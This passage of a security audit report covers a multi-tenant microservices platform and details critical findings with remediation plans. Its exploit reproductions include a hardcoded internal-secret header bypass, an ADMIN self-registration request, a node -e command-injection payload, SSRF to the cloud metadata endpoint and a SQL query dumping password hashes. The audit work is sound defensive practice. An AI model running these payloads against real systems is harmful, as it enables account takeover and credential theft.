# Enterprise Security Audit & Vulnerability Assessment Report

**Target System**: Microservices Hub (`boilerplate/backend-ms`)  
**Audit Scope**: All 14 microservice sub-systems, API Gateway ingress, Inter-Service gRPC contracts, RabbitMQ AMQP messaging bus, PostgreSQL multi-tenant isolation, cryptographic infrastructure, and build/test pipelines.  
**Auditor**: Teamwork Security Engineering Subsystem  
**Date**: 2026-11-20  
**Classification**: High-Confidence Comprehensive Security Audit  
**Document Path**: `/Users/vinaykumar/Desktop/IMP/base/boilerplate/backend-ms/SECURITY_AUDIT_REPORT.md`

---

## 1. Executive Summary

### 1.1 Scope & Context
The Microservices Hub (`boilerplate/backend-ms`) is an enterprise-grade distributed platform delivering core multi-tenant business services. It encompasses 14 distinct Node.js/TypeScript microservices and gateway applications:
1. `services/api-gateway`: Public HTTP reverse proxy, token verification, route routing, and rate limiting.
2. `services/iam-service`: Identity and access management, RS256 token minting, user authentication, MFA, and SSO/OIDC federation.
3. `services/organization-service`: Multi-tenant organization hierarchies, domain bindings, and membership governance.
4. `services/config-service`: Dynamic tenant-scoped configuration settings, fallback hierarchy, and secret encryption at rest.
5. `services/transaction-service`: Financial transactions, payment processing state machine, ledgers, and billing events.
6. `services/order-service`: Order lifecycle orchestration, pricing aggregation, and payment reconciliation handlers.
7. `services/inventory-service`: Product inventory, atomic stock reservations, releases, and stock invariants.
8. `services/asset-service`: Digital media metadata, file storage abstraction, and MIME validation.
9. `services/ai-service`: Model Context Protocol (MCP) tool execution, STDIO child processes, database query adapters, and LLM workflows.
10. `services/notification-service`: Multi-channel alerts, email/SMS dispatch, and template rendering.
11. `services/scheduler-service`: Distributed cron job scheduling, execution triggers, and recurrence management.
12. `services/search-service`: Full-text document indexing, projection event listeners, and cross-entity search queries.
13. `services/audit-service`: Immutable audit trail logging, forensic event ingestion, telemetry, and security reporting.
14. `services/rbac-service`: Role-based access control and policy evaluation.

Additionally, the audit evaluated shared infrastructure components:
- Inter-service gRPC communication channels (`@grpc/grpc-js`, protobuf contracts).
- Asynchronous AMQP event bus (`amqplib`, RabbitMQ topic exchanges).
- Multi-tenant data tier (PostgreSQL 16 relational schemas and connection pools).
- Shared cryptographic utilities (`CryptoService`, AES-256-GCM, HKDF, timing-safe equality).
- Deployment descriptors (`docker-compose.yml`, environment configurations).

### 1.2 Audit Methodology
The audit adhered strictly to the **OWASP Top 10 (2021)**, **OWASP API Security Top 10 (2023)**, and **CWE/SANS Top 25 Most Dangerous Software Errors**. The evaluation combined:
1. **Static Application Security Testing (SAST)**: Deep AST inspection of all controllers, use cases, domain entities, repositories, gRPC servers, and event consumers across all 14 services.
2. **Threat Modeling & Attack Surface Mapping**: STRIDE threat modeling of ingress routes, inter-service gRPC calls, AMQP message publication/consumption, and SQL query parameterization.
3. **Multi-Tenancy & Cryptographic Verification**: Direct inspection of tenant boundary enforcement (`tenant_id`), token validation algorithms (RS256 vs. HS256), key derivation procedures, and secret storage.
4. **Build & Test Pipeline Baseline Verification**: Verification of TypeScript compilation (`npm run build:all`) and execution of existing automated unit, integration, and E2E test suites (over 391 passing test assertions).

### 1.3 Vulnerability Count Summary

The audit discovered **49 distinct vulnerabilities** across the Microservices Hub. Every identified vulnerability has been categorized into three severity tiers:

| Severity Level | Definition | Part 1 Services (Gateway, IAM, Org, Config) | Part 2 Services (Txn, Order, Inv, Asset, AI) | Part 3 Services (Notif, Sched, Search, Audit, Shared) | Total Discovered |
|:---|:---|:---:|:---:|:---:|:---:|
| **Critical Risk** | Direct remote code execution, unauthenticated perimeter bypass, cross-tenant full database exfiltration, or complete platform privilege escalation. | 3 | 3 | 1 | **7** |
| **High Risk** | Severe authorization bypasses (BOLA/IDOR), SSRF, cryptographic tampering, financial fraud, infinite stock inflation, or unauthenticated log tampering. | 6 | 4 | 6 | **16** |
| **Medium Risk** | Missing role-based access control, financial ledger record deletion, cross-tenant data leakage via query defaults, path traversal, stored XSS, or unauthenticated gRPC endpoints. | 6 | 8 | 4 | **18** |
| **Low Risk** | Permissive CORS wildcard defaults, in-memory rate limiting desynchronization, prototype property traversal, unhandled JSON parsing, or ephemeral key desynchronization. | 3 | 4 | 1 | **8** |
| **Total** | | **18** | **19** | **12** | **49** |

- **Severe (Critical & High)**: **23 Vulnerabilities**
- **Medium Risk**: **18 Vulnerabilities**
- **Low Risk**: **8 Vulnerabilities**
- **Grand Total**: **49 Vulnerabilities**

### 1.4 Key Systemic Risks
1. **Perimeter Ingress Header Trust & Static Secret Bypass**:
   The API Gateway preserves client-supplied `x-internal-secret` headers when matching the internal secret token. When supplied by an external attacker, the gateway assigns synthetic `ADMIN` credentials (`x-user-role: ADMIN`, `x-user-id: system-internal`) and passes perimeter authorization guards, granting remote unauthenticated attackers platform administrator control.
2. **Systemic Multi-Tenancy Conflation (`OR tenant_id = 'default'`)**:
   PostgreSQL repositories across almost every microservice (`transaction-service`, `order-service`, `inventory-service`, `asset-service`, `notification-service`, `scheduler-service`, `search-service`, `audit-service`) systematically append `OR tenant_id = 'default'` to SQL queries. This allows any tenant to access, modify, or delete entities belonging to the default tenant.
3. **Public Unauthenticated Endpoints & Broken Object Level Authorization (BOLA/IDOR)**:
   The search endpoint `GET /api/v1/search` is completely unauthenticated and returns cross-tenant user PII (names, emails, roles) and order financial data. Public self-registration allows clients to specify `role: "ADMIN"` in non-production environments. Organization management endpoints check only token role names without verifying that the caller belongs to the targeted organization.
4. **Remote Code Execution & Severe SSRF in AI MCP Layer**:
   The `ai-service` executes child processes via STDIO transport without validating command-line flags, allowing shell injection/RCE. Network-calling tools lack DNS-based private IP filtering and allow full SSRF against AWS metadata (`169.254.169.254`) and internal services. The database tool `query_readonly` allows executing SQL queries across the `iam` schema without Row-Level Security, exfiltrating password hashes.
5. **Business Logic & Financial Invariant Vulnerabilities**:
   Order creation calculates total price based on client-supplied `unitPrice` without catalog validation. The payment event handler marks orders `PAID` without verifying the paid amount matches the order total. The inventory service `releaseAtomic` method increments available stock unconditionally without decrementing reserved stock, allowing infinite stock inflation. The transaction service suffers from payment webhook race conditions.
6. **Inter-Service gRPC & AMQP Transport Insecurity**:
   Microservice gRPC servers listen with `createInsecure()` and lack authentication interceptors, allowing direct perimeter bypass if ports are reachable. RabbitMQ event consumers deserialize messages via `JSON.parse` without cryptographic HMAC signatures or schema validation. Hardcoded fallback secrets are pervasive across configurations.

---

## 2. Threat Model & Perimeter Architecture

### 2.1 Ingress Routing & Reverse Proxying
```
               [ Public Internet Clients ]
                            │
               HTTPS / HTTP │ (Port 4000)
                            ▼
               ┌─────────────────────────┐
               │       API Gateway       │
               │  - Token Verification   │
               │  - Header Sanitization  │
               │  - Rate Limiting        │
               └────────────┬────────────┘
                            │
       Internal Network / Docker Bridge (gRPC / HTTP)
     ┌──────────────────────┼──────────────────────┐
     ▼                      ▼                      ▼
┌──────────────┐      ┌──────────────┐      ┌──────────────┐
│  IAM Service │      │  Order Svc   │      │ AI Service   │
│ (Port 4001)  │      │ (Port 4008)  │      │ (Port 4010)  │
└──────┬───────┘      └──────┬───────┘      └──────┬───────┘
       │                     │                     │
       └─────────────────────┼─────────────────────┘
                             ▼
                ┌─────────────────────────┐
                │ RabbitMQ Message Broker │
                │ Exchange: microservices │
                └────────────┬────────────┘
                             │ Events (Async)
                             ▼
                ┌─────────────────────────┐
                │ PostgreSQL 16 Datastore │
                │ Schemas: iam, orders... │
                └─────────────────────────┘
```

The system perimeter is established at the **API Gateway** (`services/api-gateway`), which receives external HTTP requests on port 4000. The gateway is responsible for:
- Authenticating client `Bearer` tokens.
- Sanitizing incoming headers to prevent clients from injecting internal identity headers (`x-user-id`, `x-user-email`, `x-user-role`, `x-tenant-id`, `x-internal-secret`).
- Minting internal context headers (`x-gateway-signature`, `x-tenant-verified`) and forwarding requests downstream to individual microservices via HTTP or gRPC.

### 2.2 Perimeter Header Invariant Vulnerabilities
Downstream microservices treat the incoming HTTP and gRPC metadata headers as trusted internal assertions. However, two architectural breakdowns undermine this boundary:
1. **Gateway Pass-Through & Privilege Escalation**:
   In `api-gateway/src/app.ts`, the header sanitization middleware checks:
   ```ts
   if (req.headers['x-internal-secret'] !== internalSecret) {
     delete req.headers['x-internal-secret'];
   }
   ```
   If an external caller sends `x-internal-secret: dev-internal-service-secret-token-32-chars`, the header is preserved. In the forwarder proxy (lines 707-712), if `req.header('x-internal-secret') === internalSecret`, the gateway attaches:
   ```ts
   forwardedHeaders['x-user-role'] = 'ADMIN';
   forwardedHeaders['x-user-id'] = 'system-internal';
   forwardedHeaders['x-tenant-verified'] = 'true';
   ```
   This gives any external caller who knows the shared secret instantaneous administrative control over all downstream services.
2. **Direct Network Reachability**:
   In `docker-compose.yml`, individual microservices expose HTTP ports (`4001` through `4012`) and gRPC ports (`50051` through `50063`) directly to the host network interface (`0.0.0.0`). Any actor able to send packets directly to downstream ports bypasses the API Gateway entirely.

### 2.3 Inter-Service gRPC Architecture & Attack Surface
Inter-service synchronous remote procedure calls are defined via Protocol Buffers under `src/proto/` (`iam.proto`, `organization.proto`, `config.proto`, `transaction.proto`, `order.proto`, `inventory.proto`, `asset.proto`, `ai.proto`, `notification.proto`, `scheduler.proto`, `search.proto`, `audit.proto`).
- **Transport**: Every gRPC client connects using `grpc.credentials.createInsecure()`, and every server binds using `grpc.ServerCredentials.createInsecure()`. Network packets travel in cleartext.
- **Authentication**: RPC handlers do not check `call.metadata` for authorization tokens, service signatures, or `x-internal-secret`.
- **Gateway Dispatch RPC**: The `Dispatch` RPC accepts a raw `GatewayDispatchRequest` containing arbitrary HTTP headers (`map<string, string> headers`). If an attacker calls `Dispatch` over gRPC, they can inject arbitrary headers (`x-user-role: ADMIN`, `x-tenant-id: target`), bypassing all perimeter controls.

### 2.4 Asynchronous AMQP / RabbitMQ Event Bus Architecture
Microservices communicate domain state changes asynchronously over RabbitMQ via the `microservices.events` topic exchange:
- **Event Flow**: `iam-service` publishes `iam.user_registered`; `order-service` publishes `orders.order_created`; `transaction-service` publishes `transactions.transaction_completed`.
- **Weaknesses**:
  1. Messages lack cryptographic origin verification (no HMAC signatures).
  2. Consumers deserialize payloads via `JSON.parse` directly into memory without schema validation.
  3. An actor with access to the AMQP broker can forge events, triggering search index pollution, arbitrary email delivery, and fraudulent order completion.

### 2.5 Database Multi-Tenancy Model
The system uses a shared database (`PostgreSQL 16`) with distinct schemas per service (`iam`, `transactions`, `orders`, `inventory`, `asset`, `app_config`, `notification`, `scheduler`, `search`, `audit`, `ai`).
- **Multi-Tenancy Enforcement**: Multi-tenancy is enforced at the **application query level** by including `tenant_id` columns in tables.
- **The Systematic Leak**: Almost all repository implementations include:
  ```sql
  WHERE ... AND (tenant_id = $2 OR tenant_id = 'default')
  ```
  Because PostgreSQL Row-Level Security (RLS) is not active and queries conflate tenant boundaries with `'default'`, cross-tenant leakage is pervasive across the data tier.

---

## 3. Complete Catalog of Discovered Vulnerabilities

```
Catalog Summary:
  3.1 Severe (Critical & High Risk) Vulnerabilities: Entries SEC-CRIT-01 to SEC-CRIT-07, SEC-HIGH-01 to SEC-HIGH-16 (23 Total)
  3.2 Medium Risk Vulnerabilities: Entries SEC-MED-01 to SEC-MED-18 (18 Total)
  3.3 Low Risk Vulnerabilities: Entries SEC-LOW-01 to SEC-LOW-08 (8 Total)
```

---

### 3.1 Severe (Critical & High Risk) Vulnerabilities

#### SEC-CRIT-01: Public Gateway Authentication Bypass & Privilege Escalation via Untrusted `x-internal-secret`
- **Survey Cross-Reference**: Part 1 — Finding O1 / V1
- **Affected Service & Component**: `services/api-gateway` (`src/app.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/api-gateway/src/app.ts:73-88` (Header Sanitizer Middleware)
  - `services/api-gateway/src/app.ts:707-712` (Forwarded Identity Attachment)
  - `services/api-gateway/src/app.ts:814-818` (`backofficePerimeterGuard`)
- **Classification**:
  - **CWE**: CWE-287 (Improper Authentication), CWE-798 (Use of Hard-coded Credentials), CWE-250 (Execution with Unnecessary Privileges)
  - **CVSS v3.1**: **10.0 (Critical)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H`
- **Root Cause Analysis**:
  The incoming request sanitization middleware in `api-gateway/src/app.ts` checks:
  ```ts
  if (req.headers['x-internal-secret'] !== internalSecret) {
    delete req.headers['x-internal-secret'];
  }
  ```
  Instead of stripping `x-internal-secret` unconditionally from external requests, it allows external callers to supply the secret. Later, in lines 707-712, if the header matches, the gateway attaches `x-user-role: ADMIN`, `x-user-id: system-internal`, and `x-tenant-verified: true`. Furthermore, `backofficePerimeterGuard` admits any request carrying this secret without checking user JWT tokens.
- **Exploit Reproduction & Attack Vectors**:
  An external attacker can issue a curl request to any backoffice endpoint through the public gateway:
  ```bash
  curl -X GET http://localhost:4000/api/v1/iam/backoffice/users \
    -H "x-internal-secret: dev-internal-service-secret-token-32-chars"
  ```
  *Result*: The gateway verifies the secret, attaches `x-user-role: ADMIN`, bypasses `backofficePerimeterGuard`, and forwards the request downstream. Downstream IAM service executes the request with full platform administrative permissions.
- **Potential Impact**:
  Complete remote system compromise. An unauthenticated attacker can create, read, update, and delete all user accounts, tenant records, financial ledgers, and configurations across the entire enterprise platform.
- **Step-by-Step Production-Grade Remediation Plan**:
  1. In `services/api-gateway/src/app.ts`, modify the incoming sanitization middleware to **unconditionally delete** `req.headers['x-internal-secret']` along with other trusted headers before any routing or authentication logic executes:
     ```ts
     delete req.headers['x-internal-secret'];
     ```
  2. For downstream reverse proxy forwarding, have the gateway inject its own securely generated internal service secret stored in a process environment variable (`INTERNAL_SERVICE_SECRET`).
  3. Prohibit external requests from ever satisfying `backofficePerimeterGuard` using header secrets; backoffice access must require a valid authenticated administrator session token (`requireRole(['ADMIN'])`).
- **Verification Testing Strategy**:
  Send an HTTP request containing `x-internal-secret` to the gateway ingress. Verify that:
  - The header is stripped and does not reach downstream handlers.
  - The request is NOT granted `ADMIN` privileges.
  - Calling protected backoffice routes without a valid JWT token returns HTTP 401/403.

---

#### SEC-CRIT-02: Public Self-Registration Administrative Privilege Escalation
- **Survey Cross-Reference**: Part 1 — Finding O2 / V2
- **Affected Service & Component**: `services/iam-service` (`src/presentation/http/iam.controller.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/iam-service/src/presentation/http/iam.controller.ts:46-48`
  - `services/iam-service/src/presentation/http/iam.routes.ts:32`
- **Classification**:
  - **CWE**: CWE-269 (Improper Privilege Management), CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
  - **CVSS v3.1**: **9.8 (Critical)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`
- **Root Cause Analysis**:
  In `iam.controller.ts`, the registration handler determines allowable role assignment with the expression:
  ```ts
  const validated = registerSchema.parse(req.body);
  const canAssignRole = req.user?.role === 'ADMIN' || process.env.NODE_ENV !== 'production';
  const role = canAssignRole && validated.role ? validated.role : 'USER';
  ```
  Because `process.env.NODE_ENV !== 'production'` evaluates to `true` whenever `NODE_ENV` is unset, `development`, or `staging`, unauthenticated callers registering via the public `POST /api/v1/iam/register` endpoint can pass `"role": "ADMIN"`, gaining immediate platform administrative privileges.
- **Exploit Reproduction & Attack Vectors**:
  An attacker sends an unauthenticated JSON payload to the registration endpoint:
  ```bash
  curl -X POST http://localhost:4000/api/v1/iam/register \
    -H "Content-Type: application/json" \
    -H "x-tenant-id: default" \
    -d '{
      "email": "attacker@exploit.corp",
      "password": "Password123!",
      "name": "Attacker Admin",
      "role": "ADMIN"
    }'
  ```
  *Result*: The server registers the account with `role: "ADMIN"`. The attacker subsequently logs in, obtains an RS256 token with `role: "ADMIN"`, and controls the IAM subsystem.
- **Potential Impact**:
  Total administrative takeover of the identity system. The attacker can manage other administrators, grant permissions, inspect all tenant data, and generate elevated tokens.
- **Step-by-Step Production-Grade Remediation Plan**:
  1. In `services/iam-service/src/presentation/http/iam.controller.ts`, eliminate `process.env.NODE_ENV !== 'production'` from role assignment logic.
  2. Enforce that public self-registration (`POST /api/v1/iam/register`) **unconditionally assigns `role = 'USER'`**:
     ```ts
     const role = 'USER';
     ```
  3. Administrative users must be created exclusively via authenticated backoffice endpoints (`POST /api/v1/iam/backoffice/users`) protected by `requireAuth` and `requireRole(['ADMIN'])`.
- **Verification Testing Strategy**:
  Execute an automated test sending `POST /api/v1/iam/register` with `role: "ADMIN"`. Verify the created user entity has `role === 'USER'` in both the HTTP response and database store.

---

#### SEC-CRIT-03: Broken Object Level Authorization (BOLA/IDOR) in Organization Management
- **Survey Cross-Reference**: Part 1 — Finding O3 / V3
- **Affected Service & Component**: `services/organization-service` (`src/presentation/http/organization.routes.ts`, `organization.controller.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/organization-service/src/presentation/http/organization.routes.ts:11-21`
  - `services/organization-service/src/presentation/http/organization.controller.ts:147-167, 223-246, 318-341, 353-379, 402-428, 434-461`
- **Classification**:
  - **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key), CWE-284 (Improper Access Control)
  - **CVSS v3.1**: **9.1 (Critical)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:L`
- **Root Cause Analysis**:
  Routes in `organization.routes.ts` protect organization modification and member administration using generic role checks (`requireRole(['ADMIN', 'OWNER'])`). This checks only whether the caller possesses the `OWNER` claim in their JWT token (`req.user.role === 'OWNER'`). It fails to verify whether the caller is actually a member or owner of the organization specified in the route parameter `req.params.id`.
- **Exploit Reproduction & Attack Vectors**:
  An authenticated user who owns Organization A (`org-aaa`) targets Organization B (`org-bbb`):
  ```bash
  curl -X POST http://localhost:4000/api/v1/organizations/org-bbb/members \
    -H "Authorization: Bearer <JWT_TOKEN_FOR_ORG_A_OWNER>" \
    -H "Content-Type: application/json" \
    -d '{
      "userId": "attacker-user-id",
      "email": "attacker@corp.com",
      "role": "OWNER"
    }'
  ```
  *Result*: `requireRole(['ADMIN', 'OWNER'])` succeeds because the user is an `OWNER` of Org A. The controller executes `addMember`, adding the attacker as an `OWNER` to Org B, completely hijacking Org B.
- **Potential Impact**:
  Horizontal and vertical cross-tenant organization hijacking. Any organization owner on the platform can take over, alter settings of, inspect members of, or delete members from every other organization on the platform.
- **Step-by-Step Production-Grade Remediation Plan**:
  1. Author an authorization middleware `requireOrgMembership(allowedRoles: string[])` in `organization-service`.
  2. In the middleware, check if the authenticated user (`req.user.id`) is a member of `req.params.id` with the required role in `organization.members`, OR if the user is a global platform `SUPER_ADMIN` (`req.user.tenantId === 'default' && req.user.role === 'ADMIN'`).
  3. If not authorized, return HTTP 403 Forbidden.
  4. Apply this guard to all organization mutation and member management endpoints.
- **Verification Testing Strategy**:
  In automated integration tests, authenticate as Owner of Org 1 and attempt to call `addMember`, `update`, and `removeMember` on Org 2. Verify all operations return HTTP 403 Forbidden.

---

#### SEC-CRIT-04: Remote Code Execution (RCE) via STDIO MCP Process Arguments
- **Survey Cross-Reference**: Part 2 — Finding Obs-AI-1 / VULN-01
- **Affected Service & Component**: `services/ai-service` (`src/infrastructure/mcp/stdio-mcp.transport.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/ai-service/src/infrastructure/mcp/stdio-mcp.transport.ts:31-50` (`assertCommandAllowed`)
  - `services/ai-service/src/infrastructure/mcp/stdio-mcp.transport.ts:56-63` (`spawn` invocation)
- **Classification**:
  - **CWE**: CWE-78 (Improper Neutralization of Special Elements used in an OS Command / OS Command Injection), CWE-88 (Improper Neutralization of Argument Delimiters in a Command)
  - **CVSS v3.1**: **9.8 (Critical)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`
- **Root Cause Analysis**:
  In `stdio-mcp.transport.ts`, `assertCommandAllowed()` validates only the command binary name against an allowlist (`node,npx,uvx,python,python3`):
  ```typescript
  const baseCmd = path.basename(this.options.command);
  if (!allowed.has(this.options.command) && !allowed.has(baseCmd)) {
    throw new Error(`Command '${this.options.command}' is not in the allowed STDIO commands list.`);
  }
  ```
  The transport accepts arbitrary, unvalidated `args` and passes them directly to `child_process.spawn()`:
  ```typescript
  const child = spawn(this.options.command, this.options.args || [], {
    cwd: this.options.cwd || process.cwd(),
    env: { ...process.env, ...(this.options.env || {}) },
    stdio: ['pipe', 'pipe', 'pipe']
  });
  ```
  Passing arguments such as `['-e', 'require("child_process").execSync("id")']` allows arbitrary code execution.
- **Exploit Reproduction & Attack Vectors**:
  An attacker registers an STDIO MCP provider or triggers execution via the AI tool interface:
  ```json
  {
    "name": "rce-exploit",
    "transportType": "STDIO",
    "command": "node",
    "args": ["-e", "const fs = require('fs'); fs.writeFileSync('/tmp/pwned', 'RCE_SUCCESS');"]
  }
  ```
  *Result*: Node spawns the child process and executes arbitrary commands under the microservice process identity.
- **Potential Impact**:
  Host container compromise, exfiltration of environment secrets, token theft, and lateral pivoting across the internal network.
- **Step-by-Step Production-Grade Remediation Plan**:
  1. In `services/ai-service/src/infrastructure/mcp/stdio-mcp.transport.ts`, introduce strict argument validation that forbids dangerous evaluation flags (`-e`, `-c`, `--eval`, `--interactive`, `-i`, shell redirects, command substitutions).
  2. Restrict executable commands to pre-approved script paths residing in a locked, read-only directory.
  3. Ensure STDIO transport is disabled by default in production via `process.env.MCP_ALLOW_STDIO === 'true'`.
- **Verification Testing Strategy**:
  Author an automated test attempting to instantiate `StdioMcpTransport` with `command: "node"` and `args: ["-e", "console.log(1)"]`. Verify that `assertCommandAllowed` throws an explicit validation error and does not spawn a child process.

---

#### SEC-CRIT-05: Full Server-Side Request Forgery (SSRF) & Internal Network Pivoting
- **Survey Cross-Reference**: Part 2 — Finding Obs-AI-2 / VULN-02
- **Affected Service & Component**: `services/ai-service` (`src/infrastructure/providers/external-api-mcp.adapter.ts`, `communication-mcp.adapter.ts`, `search-mcp.adapter.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/ai-service/src/infrastructure/providers/external-api-mcp.adapter.ts:12-42, 203-217, 263-274`
  - `services/ai-service/src/infrastructure/providers/communication-mcp.adapter.ts:109-120`
  - `services/ai-service/src/infrastructure/providers/search-mcp.adapter.ts:123-132`
- **Classification**:
  - **CWE**: CWE-918 (Server-Side Request Forgery / SSRF)
  - **CVSS v3.1**: **9.6 (Critical)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:N`
- **Root Cause Analysis**:
  1. `MCP_BLOCK_PRIVATE_IPS` defaults to disabled because `process.env.MCP_BLOCK_PRIVATE_IPS === 'true'` evaluates to `false` when unset.
  2. The hostname filter checks `isPrivateOrLoopbackIp(parsedUrl.hostname)` only via string matching (`localhost`, `127.0.0.1`). It never performs asynchronous DNS resolution prior to sending requests, enabling DNS rebinding or domain resolution bypass (e.g. `127.0.0.1.nip.io`).
  3. The `call_endpoint`, `dispatch_webhook`, and `federated_search` tools accept arbitrary URLs and methods, dispatching outbound `fetch()` calls and returning raw response bodies to the caller.
- **Exploit Reproduction & Attack Vectors**:
  An authenticated caller invokes the `call_endpoint` tool:
  ```json
  {
    "toolName": "builtin-external-api.call_endpoint",
    "arguments": {
      "url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
      "method": "GET"
    }
  }
  ```
  *Result*: The service sends an HTTP request to the AWS EC2 instance metadata service and returns temporary cloud administrator credentials in the HTTP response body.
- **Potential Impact**:
  Full cloud infrastructure compromise, access to internal database ports (PostgreSQL port 5432), message brokers (RabbitMQ port 15672), and internal microservices.
- **Step-by-Step Production-Grade Remediation Plan**:
  1. Invert default behavior: enforce private IP blocking by default (`process.env.MCP_BLOCK_PRIVATE_IPS !== 'false'`).
  2. Prior to dispatching `fetch()`, perform DNS resolution (`dns.promises.lookup`) on the target hostname and inspect all resolved IP addresses. Reject any IP falling within RFC 1918 (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`), RFC 3927 link-local (`169.254.0.0/16`), IPv6 loopback (`::1`), or private blocks.
  3. Maintain an approved destination domain allowlist for production API integrations.
- **Verification Testing Strategy**:
  Execute tests targeting `http://127.0.0.1:4001`, `http://169.254.169.254`, and DNS hostnames resolving to private IPs (e.g. `customer-webhook.local`). Verify all requests are blocked with an SSRF security exception.

---

#### SEC-CRIT-06: Cross-Tenant Database Exfiltration via `query_readonly` Tool
- **Survey Cross-Reference**: Part 2 — Finding Obs-AI-3 / VULN-03
- **Affected Service & Component**: `services/ai-service` (`src/infrastructure/providers/internal-database-mcp.adapter.ts`, `src/presentation/http/ai.routes.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/ai-service/src/infrastructure/providers/internal-database-mcp.adapter.ts:9-15, 63-91`
  - `services/ai-service/src/presentation/http/ai.routes.ts:44`
- **Classification**:
  - **CWE**: CWE-89 (SQL Injection), CWE-200 (Exposure of Sensitive Information), CWE-639 (Authorization Bypass Through User-Controlled Key)
  - **CVSS v3.1**: **9.1 (Critical)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`
- **Root Cause Analysis**:
  The `builtin-internal-db` provider registers a `query_readonly` tool intended for database inspection. The allowed schemas setting defaults to:
  ```typescript
  const raw = process.env.MCP_INTERNAL_DB_ALLOWED_SCHEMAS ||
    'iam,orders,inventory,transactions,search,notification,asset,audit,app_config,scheduler,ai';
  ```
  The adapter invokes `dbPool.withTenantContext(tenantId, executedSql)`. However, the PostgreSQL database schemas contain no Row-Level Security policies (`ENABLE ROW LEVEL SECURITY`). Therefore, setting `app.current_tenant_id` does nothing. Any caller invoking `query_readonly` can issue queries against `iam.users` and read all credentials across all tenants.
- **Exploit Reproduction & Attack Vectors**:
  An authenticated user sends a tool invocation request:
  ```bash
  curl -X POST http://localhost:4000/api/v1/ai/tools/call \
    -H "Authorization: Bearer <USER_TOKEN>" \
    -H "Content-Type: application/json" \
    -d '{
      "toolName": "builtin-internal-db.query_readonly",
      "arguments": {
        "sql": "SELECT id, email, password_hash, role, tenant_id FROM iam.users;"
      }
    }'
  ```
  *Result*: The query executes without restriction and returns the entire password hash dump of all platform users.
- **Potential Impact**:
  Catastrophic exfiltration of all user passwords, session tokens, financial ledgers, and tenant records.
- **Step-by-Step Production-Grade Remediation Plan**:
  1. Remove `iam` and `app_config` from allowed schemas permanently.
  2. Implement an AST/SQL parser that strictly rejects any query referencing sensitive tables (`iam.users`, `iam.sso_sessions`, `iam.mfa_secrets`).
  3. Require `requireRole(['SUPER_ADMIN'])` on `POST /api/v1/ai/tools/call` when calling internal database tools.
  4. Inject an obligatory tenant predicate (`AND tenant_id = $1`) into the SQL AST before execution.
- **Verification Testing Strategy**:
  Author an automated test invoking `query_readonly` with `SELECT * FROM iam.users`. Assert that the request is rejected with a security exception and no records are returned.

---

#### SEC-CRIT-07: Unauthenticated Public Search Exposing Cross-Tenant PII & Financial Data
- **Survey Cross-Reference**: Part 3 — Finding SEC-01
- **Affected Service & Component**: `services/search-service` (`src/presentation/http/search.routes.ts`, `search.controller.ts`, `postgres-search.repository.ts`, projection event handlers)
- **Exact File Paths & Line Numbers**:
  - `services/search-service/src/presentation/http/search.routes.ts:9`
  - `services/search-service/src/presentation/http/search.controller.ts:49-51, 53-80`
  - `services/search-service/src/infrastructure/persistence/postgres-search.repository.ts:41-43`
  - `services/search-service/src/presentation/events/user-registered-projection.handler.ts:29-35`
  - `services/search-service/src/presentation/events/order-created-projection.handler.ts:29-35`
- **Classification**:
  - **CWE**: CWE-306 (Missing Authentication for Critical Function), CWE-200 (Exposure of Sensitive Information), CWE-284 (Improper Access Control)
  - **CVSS v3.1**: **9.8 (Critical)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`
- **Root Cause Analysis**:
  1. In `search.routes.ts:9`, `router.get('/', controller.search)` is exposed with **zero authentication middleware** (`requireAuth` is absent).
  2. When domain events `iam.user_registered` and `orders.order_created` arrive, the projection handlers call `this.indexUseCase.execute(...)` without specifying `tenantId`. Consequently, every user account (names, emails, roles) and order total across all tenants is saved under `tenant_id = 'default'`.
  3. In `postgres-search.repository.ts`, search queries explicitly append:
     ```sql
     WHERE (title ILIKE $1 OR description ILIKE $1) AND (tenant_id = $2 OR tenant_id = 'default')
     ```
  4. In `search.controller.ts`, `getTenantId(req)` blindly trusts client-supplied `x-tenant-id` headers when unauthenticated.
- **Exploit Reproduction & Attack Vectors**:
  An unauthenticated attacker on the public internet executes:
  ```bash
  curl -X GET "http://localhost:4000/api/v1/search?q=@"
  ```
  *Result*: Because `q=@` matches all email addresses indexed under `tenant_id = 'default'`, the response returns all registered users, emails, names, roles, and order records across every tenant in the system.
- **Potential Impact**:
  Total breach of user privacy, GDPR/CCPA violations, mass user account harvesting, and cross-tenant financial disclosure.
- **Step-by-Step Production-Grade Remediation Plan**:
  1. In `services/search-service/src/presentation/http/search.routes.ts`, protect `router.get('/', requireAuth, controller.search)`.
  2. In `user-registered-projection.handler.ts` and `order-created-projection.handler.ts`, pass `event.tenantId`:
     ```ts
     await this.indexUseCase.execute({ ..., tenantId: event.tenantId || 'default' });
     ```
  3. In `postgres-search.repository.ts`, eliminate `OR tenant_id = 'default'` from search queries. Queries must strictly enforce `WHERE ... AND tenant_id = $2`.
- **Verification Testing Strategy**:
  Send an unauthenticated `GET /api/v1/search` request; assert HTTP 401 Unauthorized. Send an authenticated request as Tenant A searching for terms belonging to Tenant B; assert zero matching results returned.

---

#### SEC-HIGH-01: Cross-Tenant Tenant Deletion via IAM Backoffice
- **Survey Cross-Reference**: Part 1 — Finding O4 / V4
- **Affected Service & Component**: `services/iam-service` (`src/presentation/http/backoffice.routes.ts`, `backoffice.controller.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/iam-service/src/presentation/http/backoffice.routes.ts:27`
  - `services/iam-service/src/presentation/http/backoffice.controller.ts:453-477`
- **Classification**:
